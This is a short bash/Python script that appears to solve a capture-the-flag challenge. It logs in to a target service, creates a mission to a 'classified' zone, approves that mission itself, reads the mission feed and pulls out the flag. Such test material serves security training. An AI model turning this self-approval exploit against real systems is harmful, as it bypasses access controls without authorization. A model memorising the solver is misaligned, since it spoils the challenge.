#!/usr/bin/env bash
set -euo pipefail

python3 - <<'PY'
import json
import os
import re
import urllib.request

host = os.environ["TARGET_HOST"]
port = int(os.environ.get("TARGET_PORT", 59672))


def request_json(opener, host, method, path, payload=None):
    data = None if payload is None else json.dumps(payload).encode()
    headers = {"Content-Type": "application/json"}
    req = urllib.request.Request(f"http://{host}:{port}{path}", data=data, headers=headers, method=method)
    with opener.open(req, timeout=10) as resp:
        return json.loads(resp.read().decode("utf-8", errors="replace"))


def request_text(opener, host, method, path, payload=None):
    data = None if payload is None else json.dumps(payload).encode()
    headers = {"Content-Type": "application/json"}
    req = urllib.request.Request(f"http://{host}:{port}{path}", data=data, headers=headers, method=method)
    with opener.open(req, timeout=10) as resp:
        return resp.read().decode("utf-8", errors="replace")


try:
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor())
    req = urllib.request.Request(f"http://{host}:{port}/login", data=b"", method="POST")
    opener.open(req, timeout=10).read()
    create = request_json(opener, host, "POST", "/api/mission/create", {
        "target_zone": "arctic_sector_classified",
        "duration_hours": 1,
        "airplane_id": 12,
    })
    mission_id = create["mission_id"]
    request_json(opener, host, "POST", "/api/mission/approve", {"mission_id": mission_id})
    body = request_text(opener, host, "GET", f"/feed/{mission_id}")
except Exception as exc:
    raise SystemExit(f"target service is not reachable: {exc}")
m = re.search(r"flag\{[^}]+\}", body, re.IGNORECASE)
if not m:
    raise SystemExit("flag not found")
print(m.group(0))
PY
